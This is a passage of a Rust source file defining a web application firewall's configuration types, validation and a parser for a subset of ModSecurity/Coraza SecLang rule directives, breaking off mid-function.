use std::{
    borrow::Cow,
    collections::{BTreeMap, BTreeSet, HashMap, HashSet},
    fs::File,
    io::Read,
    net::IpAddr,
    path::{Path, PathBuf},
};

use anyhow::{Context, Result, anyhow, bail};
use http::{
    HeaderMap, Method,
    header::{self, HeaderName},
};
use regex::{Regex, RegexBuilder, RegexSet, RegexSetBuilder};
use serde::{Deserialize, Serialize};

use crate::ip_set::IpSet;

const DEFAULT_ANOMALY_THRESHOLD: u32 = 5;
const DEFAULT_WAF_STATUS: u16 = 403;
const DEFAULT_MAX_BODY_BYTES: usize = 128 * 1024;
const MAX_ALLOWED_BODY_BYTES: usize = 16 * 1024 * 1024;
const MAX_RULES_FILE_BYTES: usize = 16 * 1024 * 1024;
const MAX_INCLUDE_DEPTH: usize = 8;
const MAX_REMOVE_ID_RANGE: u32 = 100_000;
const REGEX_SIZE_LIMIT: usize = 10 * 1024 * 1024;
const REGEX_DFA_SIZE_LIMIT: usize = 10 * 1024 * 1024;

#[derive(Clone, Copy, Debug, Default, Deserialize, Serialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum WafMode {
    #[default]
    On,
    DetectionOnly,
    Off,
}

#[derive(Clone, Debug, Deserialize, Serialize, PartialEq, Eq, Hash)]
#[serde(rename_all = "snake_case")]
pub enum WafTarget {
    Uri,
    Query,
    Headers,
    Cookies,
    UserAgent,
    Method,
    Body,
    /// Match the raw value(s) of a specific HTTP request header (case-insensitive name).
    Header(String),
}

impl WafTarget {
    const STATIC_COUNT: usize = 7;

    #[inline]
    fn static_index(&self) -> Option<usize> {
        match self {
            Self::Uri => Some(0),
            Self::Query => Some(1),
            Self::Headers => Some(2),
            Self::Cookies => Some(3),
            Self::UserAgent => Some(4),
            Self::Method => Some(5),
            Self::Body => Some(6),
            Self::Header(_) => None,
        }
    }
}

#[derive(Clone, Copy, Debug, Default, Deserialize, Serialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum WafAction {
    #[default]
    Deny,
    Log,
    Pass,
    /// Non-disruptive continuation (SecLang `pass` without `log`): does not block, log, or
    /// short-circuit subsequent rules.
    Continue,
}

#[derive(Clone, Copy, Debug, Default, Deserialize, Serialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum WafBodyLimitAction {
    Reject,
    #[default]
    ProcessPartial,
    Skip,
}

#[derive(Clone, Debug, Deserialize, Serialize, PartialEq, Eq)]
#[serde(deny_unknown_fields)]
pub struct WafRuleConfig {
    pub id: u32,
    pub targets: Vec<WafTarget>,
    pub pattern: String,
    #[serde(default)]
    pub case_insensitive: bool,
    #[serde(default)]
    pub negate: bool,
    #[serde(default)]
    pub action: WafAction,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub status: Option<u16>,
    #[serde(default = "default_rule_score")]
    pub score: u32,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub category: Option<String>,
    #[serde(default)]
    pub msg: String,
}

#[derive(Clone, Copy, Debug, Default)]
struct ExplicitOverrides {
    mode: bool,
    inspect_body: bool,
    max_body_bytes: bool,
    body_limit_action: bool,
}

impl PartialEq for ExplicitOverrides {
    fn eq(&self, _other: &Self) -> bool {
        true
    }
}

impl Eq for ExplicitOverrides {}

#[derive(Clone, Debug, Default)]
struct IncludedFiles(Vec<PathBuf>);

impl PartialEq for IncludedFiles {
    fn eq(&self, _other: &Self) -> bool {
        true
    }
}

impl Eq for IncludedFiles {}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct WafConfig {
    pub mode: WafMode,
    pub preset_owasp: bool,
    pub anomaly_threshold: u32,
    pub status: u16,
    pub inspect_body: bool,
    pub max_body_bytes: usize,
    pub body_limit_action: WafBodyLimitAction,
    /// Path exclusions. Prefer segment-bounded trailing `/*` (e.g. `/xhttp/*`) over raw prefix
    /// globs like `/api*` (which also match `/apifoo`). Mid-path `*` wildcards are rejected.
    /// Requests containing raw or percent-decoded `..` segments, `\`, or `\0` are never excluded.
    pub exclude_paths: Vec<String>,
    pub exclude_rules: Vec<u32>,
    pub exclude_categories: Vec<String>,
    pub exclude_ips: Vec<String>,
    pub rules: Vec<WafRuleConfig>,
    pub rules_files: Vec<PathBuf>,
    /// Files already parsed inline by `parse_seclang_directives` via `Include`.
    /// Not deserializable from user-authored JSON so callers cannot suppress `rules_files`.
    included_files: IncludedFiles,
    /// Tracks scalar settings explicitly configured by caller (Caddyfile, JSON, or SecLang
    /// directives) so external `rules_files` never downgrade or overwrite explicit overrides.
    explicit_overrides: ExplicitOverrides,
}

impl Serialize for WafConfig {
    fn serialize<S>(&self, serializer: S) -> std::result::Result<S::Ok, S::Error>
    where
        S: serde::Serializer,
    {
        #[derive(Serialize)]
        struct WafConfigSer<'a> {
            #[serde(skip_serializing_if = "Option::is_none")]
            mode: Option<WafMode>,
            preset_owasp: bool,
            anomaly_threshold: u32,
            status: u16,
            #[serde(skip_serializing_if = "Option::is_none")]
            inspect_body: Option<bool>,
            #[serde(skip_serializing_if = "Option::is_none")]
            max_body_bytes: Option<usize>,
            #[serde(skip_serializing_if = "Option::is_none")]
            body_limit_action: Option<WafBodyLimitAction>,
            #[serde(skip_serializing_if = "<[String]>::is_empty")]
            exclude_paths: &'a [String],
            #[serde(skip_serializing_if = "<[u32]>::is_empty")]
            exclude_rules: &'a [u32],
            #[serde(skip_serializing_if = "<[String]>::is_empty")]
            exclude_categories: &'a [String],
            #[serde(skip_serializing_if = "<[String]>::is_empty")]
            exclude_ips: &'a [String],
            #[serde(skip_serializing_if = "<[WafRuleConfig]>::is_empty")]
            rules: &'a [WafRuleConfig],
            #[serde(skip_serializing_if = "<[PathBuf]>::is_empty")]
            rules_files: &'a [PathBuf],
        }

        let ser = WafConfigSer {
            mode: (self.explicit_overrides.mode || self.mode != WafMode::On).then_some(self.mode),
            preset_owasp: self.preset_owasp,
            anomaly_threshold: self.anomaly_threshold,
            status: self.status,
            inspect_body: (self.explicit_overrides.inspect_body || self.inspect_body)
                .then_some(self.inspect_body),
            max_body_bytes: (self.explicit_overrides.max_body_bytes
                || self.max_body_bytes != DEFAULT_MAX_BODY_BYTES)
                .then_some(self.max_body_bytes),
            body_limit_action: (self.explicit_overrides.body_limit_action
                || self.body_limit_action != WafBodyLimitAction::default())
            .then_some(self.body_limit_action),
            exclude_paths: &self.exclude_paths,
            exclude_rules: &self.exclude_rules,
            exclude_categories: &self.exclude_categories,
            exclude_ips: &self.exclude_ips,
            rules: &self.rules,
            rules_files: &self.rules_files,
        };
        ser.serialize(serializer)
    }
}

impl<'de> Deserialize<'de> for WafConfig {
    fn deserialize<D>(deserializer: D) -> std::result::Result<Self, D::Error>
    where
        D: serde::Deserializer<'de>,
    {
        #[derive(Deserialize)]
        #[serde(deny_unknown_fields)]
        struct WafConfigWire {
            #[serde(default)]
            mode: Option<WafMode>,
            #[serde(default)]
            preset_owasp: bool,
            #[serde(default = "default_anomaly_threshold")]
            anomaly_threshold: u32,
            #[serde(default = "default_waf_status")]
            status: u16,
            #[serde(default)]
            inspect_body: Option<bool>,
            #[serde(default)]
            max_body_bytes: Option<usize>,
            #[serde(default)]
            body_limit_action: Option<WafBodyLimitAction>,
            #[serde(default)]
            exclude_paths: Vec<String>,
            #[serde(default)]
            exclude_rules: Vec<u32>,
            #[serde(default)]
            exclude_categories: Vec<String>,
            #[serde(default)]
            exclude_ips: Vec<String>,
            #[serde(default)]
            rules: Vec<WafRuleConfig>,
            #[serde(default)]
            rules_files: Vec<PathBuf>,
        }

        let wire = WafConfigWire::deserialize(deserializer)?;
        Ok(Self {
            mode: wire.mode.unwrap_or_default(),
            preset_owasp: wire.preset_owasp,
            anomaly_threshold: wire.anomaly_threshold,
            status: wire.status,
            inspect_body: wire.inspect_body.unwrap_or(false),
            max_body_bytes: wire.max_body_bytes.unwrap_or_else(default_max_body_bytes),
            body_limit_action: wire.body_limit_action.unwrap_or_default(),
            exclude_paths: wire.exclude_paths,
            exclude_rules: wire.exclude_rules,
            exclude_categories: wire.exclude_categories,
            exclude_ips: wire.exclude_ips,
            rules: wire.rules,
            rules_files: wire.rules_files,
            included_files: IncludedFiles::default(),
            explicit_overrides: ExplicitOverrides {
                mode: wire.mode.is_some(),
                inspect_body: wire.inspect_body.is_some(),
                max_body_bytes: wire.max_body_bytes.is_some(),
                body_limit_action: wire.body_limit_action.is_some(),
            },
        })
    }
}

impl Default for WafConfig {
    fn default() -> Self {
        Self {
            mode: WafMode::On,
            preset_owasp: false,
            anomaly_threshold: default_anomaly_threshold(),
            status: default_waf_status(),
            inspect_body: false,
            max_body_bytes: default_max_body_bytes(),
            body_limit_action: WafBodyLimitAction::ProcessPartial,
            exclude_paths: Vec::new(),
            exclude_rules: Vec::new(),
            exclude_categories: Vec::new(),
            exclude_ips: Vec::new(),
            rules: Vec::new(),
            rules_files: Vec::new(),
            included_files: IncludedFiles::default(),
            explicit_overrides: ExplicitOverrides::default(),
        }
    }
}

fn default_anomaly_threshold() -> u32 {
    DEFAULT_ANOMALY_THRESHOLD
}

fn default_waf_status() -> u16 {
    DEFAULT_WAF_STATUS
}

fn default_max_body_bytes() -> usize {
    DEFAULT_MAX_BODY_BYTES
}

fn default_rule_score() -> u32 {
    DEFAULT_ANOMALY_THRESHOLD
}

impl WafConfig {
    pub(crate) fn mark_explicit_mode(&mut self) {
        self.explicit_overrides.mode = true;
    }

    pub(crate) fn mark_explicit_inspect_body(&mut self) {
        self.explicit_overrides.inspect_body = true;
    }

    pub(crate) fn mark_explicit_max_body_bytes(&mut self) {
        self.explicit_overrides.max_body_bytes = true;
    }

    pub(crate) fn mark_explicit_body_limit_action(&mut self) {
        self.explicit_overrides.body_limit_action = true;
    }

    /// Resolves relative `rules_files` and `included_files` entries against `base_dir`.
    pub fn resolve_relative_paths(&mut self, base_dir: &Path) {
        for path in self
            .rules_files
            .iter_mut()
            .chain(self.included_files.0.iter_mut())
        {
            if path.is_relative() {
                *path = base_dir.join(&*path);
            }
        }
    }

    /// Validates WAF configuration, external SecLang `rules_files` (including `Include`s),
    /// exclude matchers, and compiles all regular expressions.
    pub fn validate(&self, base_dir: Option<&Path>) -> Result<()> {
        if !(400..=599).contains(&self.status) {
            bail!(
                "waf status must be a valid HTTP error status in 400..=599, got {}",
                self.status
            );
        }
        if self.anomaly_threshold == 0 {
            bail!("waf anomaly_threshold must be at least 1");
        }
        if self.max_body_bytes == 0 || self.max_body_bytes > MAX_ALLOWED_BODY_BYTES {
            bail!(
                "waf max_body_bytes must be between 1 and {MAX_ALLOWED_BODY_BYTES}, got {}",
                self.max_body_bytes
            );
        }
        for path in &self.exclude_paths {
            if path.is_empty() || !path.starts_with('/') || path.contains('\0') {
                bail!("invalid waf exclude_path {path:?}; must start with '/' and contain no NUL");
            }
            if path.strip_suffix('*').unwrap_or(path).contains('*') {
                bail!(
                    "invalid waf exclude_path {path:?}; wildcard '*' is only supported as a trailing prefix glob"
                );
            }
        }
        if !self.exclude_ips.is_empty() {
            IpSet::from_specs(&self.exclude_ips).context("invalid waf exclude_ips")?;
        }
        for rule in &self.rules {
            validate_rule_config(rule)?;
        }
        // Compile against effective config (loading any external rules_files) to verify everything.
        let _ = WafEngine::compile_with_base(self, base_dir)?;
        Ok(())
    }

    /// Returns all filesystem paths referenced by `rules_files` and any nested SecLang `Include`
    /// directives, so `ProtectedPaths` and `SIGUSR1` can protect and track them.
    pub fn referenced_files(&self) -> Vec<PathBuf> {
        let mut out = Vec::new();
        let mut seen_out: HashSet<PathBuf> = HashSet::new();
        let mut visited_stack: HashSet<PathBuf> = HashSet::new();
        for path in self.rules_files.iter().chain(self.included_files.0.iter()) {
            collect_referenced_files(path, 0, &mut visited_stack, &mut seen_out, &mut out);
        }
        out
    }
}

fn validate_rule_config(rule: &WafRuleConfig) -> Result<()> {
    if rule.id == 0 {
        bail!("waf rule id must be at least 1");
    }
    if rule.targets.is_empty() {
        bail!("waf rule {} must specify at least one target", rule.id);
    }
    for target in &rule.targets {
        if let WafTarget::Header(name) = target
            && (name.is_empty()
                || HeaderName::from_bytes(name.to_ascii_lowercase().as_bytes()).is_err())
        {
            bail!("waf rule {} has invalid header target {name:?}", rule.id);
        }
    }
    if rule.pattern.is_empty() {
        bail!("waf rule {} must specify a non-empty pattern", rule.id);
    }
    if let Some(status) = rule.status
        && !(400..=599).contains(&status)
    {
        bail!(
            "waf rule {} status must be in 400..=599, got {status}",
            rule.id
        );
    }
    let effective = build_effective_pattern(&rule.pattern, rule.case_insensitive);
    RegexBuilder::new(&effective)
        .size_limit(REGEX_SIZE_LIMIT)
        .dfa_size_limit(REGEX_DFA_SIZE_LIMIT)
        .build()
        .with_context(|| format!("invalid regex in waf rule {}", rule.id))?;
    Ok(())
}

fn build_effective_pattern(pattern: &str, case_insensitive: bool) -> Cow<'_, str> {
    if case_insensitive {
        Cow::Owned(format!("(?i:{pattern})"))
    } else {
        Cow::Borrowed(pattern)
    }
}

fn read_rules_file_bounded(path: &Path) -> Result<String> {
    let mut options = File::options();
    options.read(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.custom_flags(libc::O_NONBLOCK);
    }
    let file = options
        .open(path)
        .with_context(|| format!("could not open WAF rules file {}", path.display()))?;
    if !file
        .metadata()
        .with_context(|| format!("could not stat WAF rules file {}", path.display()))?
        .is_file()
    {
        bail!("WAF rules file is not a regular file: {}", path.display());
    }
    let mut bytes = Vec::new();
    file.take((MAX_RULES_FILE_BYTES + 1) as u64)
        .read_to_end(&mut bytes)
        .with_context(|| format!("could not read WAF rules file {}", path.display()))?;
    if bytes.len() > MAX_RULES_FILE_BYTES {
        bail!(
            "WAF rules file exceeds {MAX_RULES_FILE_BYTES} bytes: {}",
            path.display()
        );
    }
    String::from_utf8(bytes)
        .with_context(|| format!("WAF rules file is not valid UTF-8: {}", path.display()))
}

fn collect_referenced_files(
    path: &Path,
    depth: usize,
    visited: &mut HashSet<PathBuf>,
    seen_out: &mut HashSet<PathBuf>,
    out: &mut Vec<PathBuf>,
) {
    if seen_out.insert(path.to_path_buf()) {
        out.push(path.to_path_buf());
    }
    if depth >= MAX_INCLUDE_DEPTH {
        return;
    }
    let key = path.canonicalize().unwrap_or_else(|_| path.to_path_buf());
    if !visited.insert(key.clone()) {
        return;
    }
    if let Ok(content) = read_rules_file_bounded(path) {
        let base_dir = path.parent();
        for (_, logical_line) in join_seclang_lines(&content) {
            if let Ok(tokens) = tokenize_seclang_line(&logical_line)
                && let Some(first) = tokens.first()
                && first.eq_ignore_ascii_case("include")
                && tokens.len() == 2
            {
                let inc_path = resolve_include_path(&tokens[1], base_dir);
                collect_referenced_files(&inc_path, depth + 1, visited, seen_out, out);
            }
        }
    }
    visited.remove(&key);
}

fn resolve_include_path(raw: &str, base_dir: Option<&Path>) -> PathBuf {
    let p = Path::new(raw);
    if p.is_absolute() {
        p.to_path_buf()
    } else if let Some(base) = base_dir {
        base.join(p)
    } else {
        p.to_path_buf()
    }
}

/// Parses a ModSecurity / Coraza SecLang directive subset into `cfg`.
///
/// Supports comments (`#`), backslash line continuations, `SecRuleEngine`,
/// `SecRequestBodyAccess`, `SecRequestBodyLimit`, `SecRequestBodyLimitAction`,
/// `SecRuleRemoveById`, `Include`, and `SecRule`.
pub fn parse_seclang_directives(
    input: &str,
    base_dir: Option<&Path>,
    cfg: &mut WafConfig,
) -> Result<()> {
    let mut active_includes = HashSet::new();
    parse_seclang_inner(input, base_dir, cfg, 0, &mut active_includes)
}

fn parse_seclang_inner(
    input: &str,
    base_dir: Option<&Path>,
    cfg: &mut WafConfig,
    depth: usize,
    active_includes: &mut HashSet<PathBuf>,
) -> Result<()> {
    for (line_no, logical_line) in join_seclang_lines(input) {
        let tokens = tokenize_seclang_line(&logical_line)
            .with_context(|| format!("SecLang syntax error at line {line_no}"))?;
        if tokens.is_empty() {
            continue;
        }
        let directive = tokens[0].as_str();
        let args = &tokens[1..];
        match directive.to_ascii_lowercase().as_str() {
            "secruleengine" => {
                let [mode] = args else {
                    bail!(
                        "line {line_no}: SecRuleEngine expects 1 argument (On|DetectionOnly|Off)"
                    );
                };
                cfg.mode = match mode.to_ascii_lowercase().as_str() {
                    "on" => WafMode::On,
                    "detectiononly" => WafMode::DetectionOnly,
                    "off" => WafMode::Off,
                    other => {
                        bail!(
                            "line {line_no}: unsupported SecRuleEngine mode {other:?}; expected On, DetectionOnly, or Off"
                        );
                    }
                };
                cfg.explicit_overrides.mode = true;
            }
            "secrequestbodyaccess" => {
                let [flag] = args else {
                    bail!("line {line_no}: SecRequestBodyAccess expects 1 argument (On|Off)");
                };
                cfg.inspect_body = match flag.to_ascii_lowercase().as_str() {
                    "on" => true,
                    "off" => false,
                    other => {
                        bail!(
                            "line {line_no}: unsupported SecRequestBodyAccess value {other:?}; expected On or Off"
                        );
                    }
                };
                cfg.explicit_overrides.inspect_body = true;
            }
            "secrequestbodylimit" => {
                let [limit] = args else {
                    bail!("line {line_no}: SecRequestBodyLimit expects 1 integer byte argument");
                };
                let parsed: usize = limit.parse().with_context(|| {
                    format!("line {line_no}: invalid SecRequestBodyLimit {limit:?}")
                })?;
                if parsed == 0 || parsed > MAX_ALLOWED_BODY_BYTES {
                    bail!(
                        "line {line_no}: SecRequestBodyLimit must be between 1 and {MAX_ALLOWED_BODY_BYTES}"
                    );
                }
                cfg.max_body_bytes = parsed;
                cfg.explicit_overrides.max_body_bytes = true;
            }
            "secrequestbodylimitaction" => {
                let [action] = args else {
                    bail!(
                        "line {line_no}: SecRequestBodyLimitAction expects 1 argument (Reject|ProcessPartial)"
                    );
                };
                cfg.body_limit_action = match action.to_ascii_lowercase().as_str() {
                    "reject" => WafBodyLimitAction::Reject,
                    "processpartial" | "process_partial" => WafBodyLimitAction::ProcessPartial,
                    "skip" => WafBodyLimitAction::Skip,
                    other => {
                        bail!(
                            "line {line_no}: unsupported SecRequestBodyLimitAction {other:?}; expected Reject, ProcessPartial, or Skip"
                        );
                    }
                };
                cfg.explicit_overrides.body_limit_action = true;
            }
            "secruleremovebyid" => {
                if args.is_empty() {
                    bail!(
                        "line {line_no}: SecRuleRemoveById requires at least one rule ID or range"
                    );
                }
                for spec in args {
                    if let Some((start_s, end_s)) = spec.split_once('-') {
                        let start: u32 = start_s.parse().with_context(|| {
                            format!("line {line_no}: invalid rule ID range {spec:?}")
                        })?;
                        let end: u32 = end_s.parse().with_context(|| {
                            format!("line {line_no}: invalid rule ID range {spec:?}")
                        })?;
                        if start == 0 || end < start {
                            bail!("line {line_no}: invalid rule ID range {spec:?}");
                        }
                        if end - start > MAX_REMOVE_ID_RANGE {
                            bail!(
                                "line {line_no}: SecRuleRemoveById range {spec:?} exceeds {MAX_REMOVE_ID_RANGE} IDs"
                            );
                        }
                        cfg.exclude_rules.extend(start..=end);
                    } else {
                        let id: u32 = spec
                            .parse()
                            .with_context(|| format!("line {line_no}: invalid rule ID {spec:?}"))?;
                        if id == 0 {
                            bail!("line {line_no}: rule ID must be positive");
                        }
                        cfg.exclude_rules.push(id);
                    }
                }
                cfg.exclude_rules.sort_unstable();
                cfg.exclude_rules.dedup();
            }
            "include" => {
                let [raw_path] = args else {
                    bail!("line {line_no}: Include expects 1 file path argument");
                };
                if depth >= MAX_INCLUDE_DEPTH {
                    bail!(
                        "line {line_no}: Include recursion depth exceeded ({MAX_INCLUDE_DEPTH}) for {raw_path:?}"
                    );
                }
                let path = resolve_include_path(raw_path, base_dir);
                let canon = path.canonicalize().unwrap_or_else(|_| path.clone());
                if !active_includes.insert(canon.clone()) {
                    bail!(
                        "line {line_no}: circular Include detected for {}",
                        path.display()
                    );
                }
                let content = match read_rules_file_bounded(&path) {
                    Ok(content) => content,
                    Err(err) => {
                        active_includes.remove(&canon);
                        return Err(err).with_context(|| {
                            format!("line {line_no}: failed to Include {raw_path:?}")
                        });
                    }
                };
                if !cfg.included_files.0.contains(&path) {
                    cfg.included_files.0.push(path.clone());
                }
                let res =
                    parse_seclang_inner(&content, path.parent(), cfg, depth + 1, active_includes);
                active_includes.remove(&canon);
                res.with_context(|| format!("in included WAF rules file {}", path.display()))?;
            }
            "secrule" => {
                if args.len() < 2 || args.len() > 3 {
                    bail!("line {line_no}: SecRule expects <VARS> \"<operator>\" [\"<actions>\"]");
                }
                let vars_str = &args[0];
                let op_str = &args[1];
                let actions_str = args.get(2).map(String::as_str).unwrap_or("");
                let rule = parse_secrule(vars_str, op_str, actions_str)
                    .with_context(|| format!("line {line_no}: invalid SecRule"))?;
                if let Some(existing) = cfg.rules.iter_mut().find(|r| r.id == rule.id) {
                    *existing = rule;
                } else {
                    cfg.rules.push(rule);
                }
            }
            _ => {
                bail!("line {line_no}: unsupported SecLang directive {directive:?}");
            }
        }
    }
    Ok(())
}

fn join_seclang_lines(input: &str) -> Vec<(usize, String)> {
    let input = input.strip_prefix('\u{feff}').unwrap_or(input);
    let mut logical = Vec::new();
    let mut current = String::new();
    let mut start_line = 0usize;

    for (idx, raw) in input.lines().enumerate() {
        let line_no = idx + 1;
        let trimmed_end = raw.trim_end_matches('\r');
        let trimmed = trimmed_end.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        if current.is_empty() {
            start_line = line_no;
        }
        let trailing_backslashes = trimmed_end
            .bytes()
            .rev()
            .take_while(|&b| b == b'\\')
            .count();
        if trailing_backslashes % 2 == 1 {
            let without_bs = &trimmed_end[..trimmed_end.len() - 1];
            if !current.is_empty() {
                current.push(' ');
            }
            current.push_str(without_bs.trim_start());
        } else {
            if !current.is_empty() {
                current.push(' ');
            }
            current.push_str(trimmed_end.trim_start());
            logical.push((start_line, std::mem::take(&mut current)));
        }
    }
    if !current.is_empty() {
        logical.push((start_line, current));
    }
    logical
}

fn tokenize_seclang_line(line: &str) -> Result<Vec<String>> {
    let mut tokens = Vec::new();
    let mut chars = line.chars().peekable();
    while let Some(&ch) = chars.peek() {
        if ch.is_ascii_whitespace() {
            chars.next();
            continue;
        }
        if ch == '#' && tokens.is_empty() {
            break;
        }
        if ch == '"' || ch == '\'' {
            let quote = ch;
            chars.next();
            let mut buf = String::new();
            let mut closed = false;
            while let Some(c) = chars.next() {
                if c == '\\' {
                    if let Some(&next) = chars.peek() {
                        if next == quote {
                            buf.push(quote);
                            chars.next();
                            continue;
                        }
                        if next == '\\' {
                            buf.push('\\');
                            chars.next();
                            continue;
                        }
                    }
                    buf.push('\\');
                } else if c == quote {
                    closed = true;
                    break;
                } else {
                    buf.push(c);
                }
            }
            if !closed {
                bail!("unterminated quoted string in SecLang directive");
            }
            tokens.push(buf);
        } else {
            let mut buf = String::new();
            while let Some(&c) = chars.peek() {
                if c.is_ascii_whitespace() {
                    break;
                }
                buf.push(c);
                chars.next();
            }
            tokens.push(buf);
        }
    }
    Ok(tokens)
}

fn parse_secrule(vars_str: &str, op_str: &str, actions_str: &str) -> Result<WafRuleConfig> {
    let mut targets = Vec::new();
    let mut push_target = |target: WafTarget| {
        if !targets.contains(&target) {
            targets.push(target);
        }
    };
    for raw_var in vars_str.split('|') {
        let var = raw_var.trim();
        if var.is_empty() {
            continue;
        }
        let upper = var.to_ascii_uppercase();
        if let Some(hdr_name) = upper.strip_prefix("REQUEST_HEADERS:") {
            if hdr_name.is_empty() {
                bail!("empty header name in REQUEST_HEADERS:");
            }
            let lower_name = hdr_name.to_ascii_lowercase();
            if lower_name == "user-agent" {
                push_target(WafTarget::UserAgent);
            } else {
                HeaderName::from_bytes(lower_name.as_bytes()).with_context(|| {
                    format!("invalid header name in REQUEST_HEADERS:{hdr_name}")
                })?;
                push_target(WafTarget::Header(lower_name));
            }
            continue;
        }
        match upper.as_str() {
            "REQUEST_URI" | "REQUEST_URI_RAW" => {
                push_target(WafTarget::Uri);
                push_target(WafTarget::Query);
            }
            "REQUEST_FILENAME" => push_target(WafTarget::Uri),
            "QUERY_STRING" | "ARGS_GET" | "ARGS_GET_NAMES" => push_target(WafTarget::Query),
            "ARGS" | "ARGS_NAMES" => {
                push_target(WafTarget::Query);
                push_target(WafTarget::Body);
            }
            "ARGS_POST" | "ARGS_POST_NAMES" | "REQUEST_BODY" => push_target(WafTarget::Body),
            "REQUEST_HEADERS" | "REQUEST_HEADERS_NAMES" => push_target(WafTarget::Headers),
            "REQUEST_COOKIES" | "REQUEST_COOKIES_NAMES" => push_target(WafTarget::Cookies),
            "REQUEST_METHOD" => push_target(WafTarget::Method),
            _ => bail!("unsupported SecRule variable {var:?}"),
        }
    }
    if targets.is_empty() {
        bail!("SecRule specifies no targets");
    }

    let (negate, rest) = if let Some(stripped) = op_str.strip_prefix('!') {
        (true, stripped)
    } else {
        (false, op_str)
    };
    let mut case_insensitive = false;
    let pattern = if let Some(after_at) = rest.strip_prefix('@') {
        let (op_name, arg) = match after_at.find(|c: char| c.is_ascii_whitespace()) {
            Some(pos) => (&after_at[..pos], after_at[pos..].trim_start()),
            None => (after_at, ""),
        };
        match op_name.to_ascii_lowercase().as_str() {
            "rx" => {
                if arg.is_empty() {
                    bail!("@rx operator requires a pattern");
                }
                arg.to_owned()
            }
            "contains" => {
                if arg.is_empty() {
                    bail!("@contains operator requires a pattern");
                }
                regex::escape(arg)
            }
            "streq" => format!("^{}$", regex::escape(arg)),
            "beginswith" => {
                if arg.is_empty() {
                    bail!("@beginsWith operator requires a pattern");
                }
                format!("^{}", regex::escape(arg))
            }
            "endswith" => {
                if arg.is_empty() {
                    bail!("@endsWith operator requires a pattern");
                }
                format!("{}$", regex::escape(arg))
            }
            "pm" => {
                let words: Vec<String> = arg
                    .split_ascii_whitespace()
                    .filter(|w| !w.is_empty())
                    .map(regex::escape)
                    .collect();
                if words.is_empty() {
                    bail!("@pm operator requires at least one phrase");
                }
                // Per ModSecurity/Coraza semantics, `@pm` is inherently case-insensitive even
                // when `t:none` is specified, so embed `(?i:...)` directly in the operator regex.
                format!("(?i:{})", words.join("|"))
            }
            other => bail!("unsupported SecRule operator @{other}"),
        }
    } else {
        if rest.is_empty() {
            bail!("SecRule operator pattern must not be empty");
        }
        rest.to_owned()
    };

    let mut id: Option<u32> = None;
    let mut disruptive_action: Option<WafAction> = None;
    let mut saw_pass = false;
    let mut saw_log = false;
    let mut saw_nolog = false;
    let mut status: Option<u16> = None;
    let mut score: u32 = DEFAULT_ANOMALY_THRESHOLD;
    let mut category: Option<String> = None;
    let mut msg = String::new();

    for raw_act in split_seclang_actions(actions_str)? {
        let act = raw_act.trim();
        if act.is_empty() {
            continue;
        }
        let (key, val) = match act.split_once(':') {
            Some((k, v)) => (
                k.trim().to_ascii_lowercase(),
                Some(unquote_action_value(v.trim())),
            ),
            None => (act.to_ascii_lowercase(), None),
        };
        match key.as_str() {
            "id" => {
                let v = val.ok_or_else(|| anyhow!("SecRule id action requires a value"))?;
                let parsed: u32 = v
                    .parse()
                    .with_context(|| format!("invalid SecRule id {v:?}"))?;
                if parsed == 0 {
                    bail!("SecRule id must be positive");
                }
                id = Some(parsed);
            }
            "deny" | "block" => {
                disruptive_action = Some(WafAction::Deny);
            }
            "allow" => {
                disruptive_action = Some(WafAction::Pass);
            }
            "pass" => {
                // SecLang `pass` is non-disruptive (continue evaluating subsequent rules).
                // It must NEVER act as a short-circuit allowlist (`WafAction::Pass`).
                saw_pass = true;
            }
            "log" => {
                saw_log = true;
                saw_nolog = false;
            }
            "nolog" => {
                saw_nolog = true;
                saw_log = false;
            }
            "auditlog" | "noauditlog" | "capture" | "multiMatch" | "multimatch" => {}
            "status" => {
                let v = val.ok_or_else(|| anyhow!("SecRule status action requires a value"))?;
                let parsed: u16 = v
                    .parse()
                    .with_context(|| format!("invalid SecRule status {v:?}"))?;
                if !(400..=599).contains(&parsed) {
                    bail!("SecRule status must be in 400..=599, got {parsed}");
                }
                status = Some(parsed);
            }
            "phase" => {
                let v = val.ok_or_else(|| anyhow!("SecRule phase action requires a value"))?;
                if !matches!(v.to_ascii_lowercase().as_str(), "1" | "2" | "request") {
                    bail!("unsupported SecRule phase {v:?}; expected 1 or 2");
                }
            }
            "msg" => {
                msg = val.ok_or_else(|| anyhow!("SecRule msg action requires a value"))?;
            }
            "severity" => {
                let v = val.ok_or_else(|| anyhow!("SecRule severity action requires a value"))?;
                score = match v.to_ascii_uppercase().as_str() {
                    "EMERGENCY" | "ALERT" | "CRITICAL" | "2" => 5,
                    "ERROR" | "3" => 4,
                    "WARNING" | "4" => 3,
                    "NOTICE" | "5" => 2,
                    "INFO" | "DEBUG" | "6" | "7" => 1,
                    other => bail!("unsupported SecRule severity {other:?}"),
                };
            }
            "t" => {
                let v = val.ok_or_else(|| anyhow!("SecRule transform t: requires a value"))?;
                match v.to_ascii_lowercase().as_str() {
                    "none" => case_insensitive = false,
                    "lowercase" => case_insensitive = true,
                    "urldecode" | "urldecodeuni" => {
                        let all_decoded = targets.iter().all(|t| {
                            matches!(
                                t,
                                WafTarget::Uri
                                    | WafTarget::Query
                                    | WafTarget::Cookies
                                    | WafTarget::Body
                            )
                        });
                        if !all_decoded {
                            bail!(
                                "SecRule transform t:{v} is only supported on URI/Query/Cookies/Body targets"
                            );
                        }
                    }
                    other => bail!("unsupported SecRule transform t:{other}"),
                }
            }
            "tag" => {
                if let Some(v) = val
                    && category.is_none()
                    && !v.is_empty()
                {
                    let normalized = v.strip_prefix("attack-").unwrap_or(&v).to_ascii_lowercase();
                    category = Some(normalized);
                }
            }
            "rev" | "ver" | "maturity" | "accuracy" => {}
            other => bail!("unsupported SecRule action {other:?}"),
        }
    }

    let id = id.ok_or_else(|| anyhow!("SecRule requires an id:<N> action"))?;
    let resolved_action = if let Some(act) = disruptive_action {
        act
    } else if saw_pass {
        if saw_log && !saw_nolog {
            WafAction::Log
        } else {
            WafAction::Continue
        }
    } else if saw_log && !saw_nolog {
        WafAction::Log
    } else {
